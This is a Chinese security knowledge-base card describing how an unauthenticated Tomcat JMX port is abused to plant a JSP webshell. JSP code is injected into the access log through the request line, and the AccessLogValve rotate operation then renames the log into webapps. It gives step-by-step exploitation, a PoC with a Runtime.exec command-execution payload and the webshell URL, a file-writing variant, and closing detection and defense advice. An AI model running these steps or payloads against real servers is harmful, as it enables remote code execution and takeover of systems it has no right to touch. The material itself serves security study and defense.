---
id: web-java-component-tomcat-jmx-accesslogvalve-rotate-webshell
title: Tomcat JMX 调用 AccessLogValve.rotate 日志转存写 WebShell：请求行注入 JSP 进 access log，rotate(newFileName) 把当前日志改名为 webapps 下 .jsp
type: scenario
domain: web
path: web/java/component/tomcat
technique: jmx-accesslogvalve-rotate-webshell
tags:
- java
- tomcat
- jmx
- jconsole
- accesslogvalve
- mbean
- log-poisoning
- webshell
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1438
  verified_at: '2026-12-20T19:37:27+08:00'
  notes: 已对照原文及图片核对：图04 显示 AccessLogValve 操作 boolean rotate(String newFileName) 及输入 ../webapps...；图02 VM 概要含 catalina.home=/opt/apache-tomcat-8.0.3 与 jmxremote 无认证参数；图05 显示带空格 JSP 请求行返回 505；原文仅称『操作』未点名 rotate，卡片按 Tomcat AccessLogValve rotate 语义（相对日志目录重命名当前日志）还原且标注原文两种路径写法；未运行 Tomcat/jconsole
url: /docs/web/java/component/tomcat/web-java-component-tomcat-jmx-accesslogvalve-rotate-webshell/
draft: false
kb_aliases:
- AccessLogValve rotate 写 webshell
- AccessLogValve 日志转存 webshell
- Tomcat JMX 上传 webshell
- jconsole AccessLogValve rotate
- Tomcat access log 日志投毒写 JSP
- rotate(newFileName) webshell
- Tomcat JMX 写 JSP 后门
---

## 一句话结论

当 Tomcat 的 JMX 管理端（如 RMI 1099，未认证）可达时，可经 jconsole / 任意 JMX 客户端调用 `Catalina → Valve → localhost → AccessLogValve` 这个 MBean 的 `rotate(String newFileName)` 操作：先向 Tomcat 发一条请求行（URL query）里带 JSP 脚本的请求，使访问日志的请求行字段原文记下 `<% ... %>` 代码；rotate 会把当前 access log 文件重命名为 newFileName（相对路径相对日志目录），把它指到 `../webapps/docs/test11.jsp` 后，访问该 JSP 就得到 webshell。

## 原理

- **AccessLogValve 与 `%r`**：Tomcat 默认在 server.xml 的 Host 下启用 `AccessLogValve`（访问日志 Valve，日志目录默认 `logs`）；每行日志按 `pattern` 拼出，默认包含 `%r`（请求行：方法 + URI + `?query` + 协议）。请求行里的 query 串被原样写进日志，因此 `GET /test?<%...%> HTTP/1.1` 这一行会带着 JSP 代码落进日志文件。
- **AccessLogValve 暴露为 MBean**：它在 jconsole 的 MBeans 树里位于 `Catalina → Valve → localhost → AccessLogValve`，提供管理操作——`rotate(String newFileName)` 把当前正在写的日志文件重命名（newFileName 为相对路径时相对日志目录，如 `../webapps/docs/test11.jsp`；也可用绝对路径 `/opt/apache-tomcat-8.0.3/webapps/docs/test11.jsp`，原文两种写法均测试成功）；改名后 Valve 打开新的日志文件继续写。
- **日志即 JSP**：日志文件是文本，除注入的 `<% ... %>` 脚本行外其余行只是模板文本（HTML）；被改名为 webapps 下 `.jsp` 后 Tomcat 会把它当 JSP 编译。原文的脚本行是 `<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>`，访问 `/docs/test11.jsp?cmd=id` 即可执行命令。
- **为什么 JMX 调用可行**：原文的暴露配置为 `CATALINA_OPTS` 加 `-Dcom.sun.management.jmxremote.port=1099 -Dcom.sun.management.jmxremote.authenticate=false -Dcom.sun.management.jmxremote.ssl=false`，任何能连 1099 的客户端都等价 MBeanServer 管理员，可枚举 MBean、读属性、调操作（jconsole 远程连接 `host:1099` 即可）。
- **请求行不能有空格**：把带空格（如 `<%@ page ... %>`）的完整 JSP 直接塞进请求行，Tomcat 解析请求行失败返回 505 HTTP Version Not Supported（原文图 05），载荷不能这样落地；原文先用无空格的简单脚本行，再用 jmx.py 声明“解决了 url 编码问题”（原文贴出的该脚本请求构造段被注释、并不完整）。
- **路径依赖**：相对 newFileName 相对日志目录，要落到 `webapps/<app>/` 必须知道 catalina.home（可由 jconsole 的 VM 概要里 `-Dcatalina.home=...` 读到）或使用绝对路径。

## 触发条件

- Tomcat 暴露远程 JMX 且未认证（`-Dcom.sun.management.jmxremote.port=1099 -Dcom.sun.management.jmxremote.authenticate=false -Dcom.sun.management.jmxremote.ssl=false`），或攻击者已有 JMX 访问能力。
- 目标 Host 配置了 AccessLogValve（Tomcat 默认配置即有），且日志文件所在位置与 webapps 处于同一 catalina.home（或知道绝对路径）。
- 攻击者能向 Tomcat HTTP 端口发请求（写入含 JSP 的请求行），并能在 webapps 现有的可访问 webapp（如默认 `docs`）下落地文件。
- 需要知道 `catalina.home`（绝对路径写法）或依赖 `../webapps/...` 相对日志目录的相对路径。

## 利用步骤

1. `jconsole host:1099` 远程连接（无凭证）；在「VM 概要」确认 `-Dcatalina.home`（原文 `/opt/apache-tomcat-8.0.3`）。
2. 在 MBeans 页展开 `Catalina → Valve → localhost → AccessLogValve → 操作`，确认存在 `boolean rotate(String newFileName)`。
3. 向 Tomcat 发送一条请求行含无空格 JSP 脚本的请求，例如 `GET /test?<%Runtime.getRuntime().exec(request.getParameter("cmd"));%> HTTP/1.1`（任意不存在的路径即可）；该请求行被写进当前 access log。
4. 在 jconsole 调 `rotate`，newFileName 填 `../webapps/docs/test11.jsp`（相对日志目录；或 `/opt/apache-tomcat-8.0.3/webapps/docs/test11.jsp` 绝对路径）。当前日志文件随即被改名为该 JSP。
5. 访问 `http://host:8080/docs/test11.jsp?cmd=id` 得到命令执行。
6. 变体：把请求行换成文件写出型 JSP（原文第二种载荷：`act=yoco&url=<目标文件>&smart=<文本>`，默认 url 为 `application.getRealPath("/")`，删除同名文件后写入文本），rotate 成功后即可借它往任意路径写文件；该载荷含空格，需按原文思路处理 URL 编码。

## PoC

```http
# 1) 把无空格 JSP 脚本送进 access log 的请求行（原文步骤 1）
GET /test?<%Runtime.getRuntime().exec(request.getParameter("cmd"));%> HTTP/1.1
Host: 192.168.1.100:8080
```

```text
# 2) jconsole -> MBeans -> Catalina -> Valve -> localhost -> AccessLogValve -> 操作
boolean rotate(newFileName = "../webapps/docs/test11.jsp")    # 原文测试成功
# 等价绝对路径：/opt/apache-tomcat-8.0.3/webapps/docs/test11.jsp
```

```text
# 3) 访问 webshell
http://192.168.1.100:8080/docs/test11.jsp?cmd=id
```

原文的 `jmx.py`（Python2，urllib2）声明用于 URL 编码后自动发送请求行载荷，但贴出的代码把请求构造与 `urlopen(request)` 之间的部分注释掉了、不完整，无法直接运行。

## 变体与关联

- 同一 AccessLogValve 组件的另一入口：[[web-java-framework-spring-cve-2022-22965-accesslogvalve-webshell]]（Spring4Shell 用数据绑定改 pattern/suffix/directory，把日志直接写成当前请求触发的 JSP；入口是 Spring 参数绑定，不是 JMX）。本卡入口是 JMX MBean 操作 rotate 的“改名已有日志”。
- Tomcat JMX 未授权的其它 sink：[[web-java-rmi-jmx-mlet-remote-mbean-load-rce]]（MLet 加载远程 MBean 直接 RCE）、[[web-java-rmi-jmx-mbean-invoke-argument-deserialization]]（invoke 参数反序列化）。
- 其它写马/内存马路径：[[web-java-component-tomcat-manager-basic-weak-auth-war-deploy]]（manager 弱口令部署 WAR）、[[web-java-component-tomcat-valve-memshell]]（运行时向 Pipeline 塞恶意 Valve 的内存马）。
- 变体：newFileName 可指向任一可访问 webapp 的路径（`../webapps/<app>/<name>.jsp`）；脚本行可按需换成其它无空格 JSP 写法；rotate 后日志继续写在新的日志文件，落到 webapps 的是改名那一刻的快照。
- 边界：JMX 必须可调用；AccessLogValve 被关闭则无此操作；请求行含空格会被 505 拒掉；相对路径语义以日志目录为基准，路径弄错时 rotate 返回 false。

## 检测与防御

- 检测：JMX 端口（1099/RMI）对外暴露；对 AccessLogValve 的 `rotate` 操作调用（JMX 审计/管理口访问日志）；access log 中出现含 `<%`、`Runtime.getRuntime()` 的请求行；webapps 目录新增内容为访问日志格式的 `.jsp`（含 IP、时间戳、`"GET ... HTTP/1.1"` 行）；请求 URI 含 `%3C%25` 等 JSP 标记编码。
- 防御：生产环境不暴露远程 JMX，必须远程时启用 `authenticate=true` + `ssl=true` 并限制来源 IP；不使用 `authenticate=false`；删除默认 `docs`/`examples` 等 webapp；让 AccessLogValve 目录位于 webapps 之外且 Web 不可达；对 JVM 管理端口做网络 ACL。
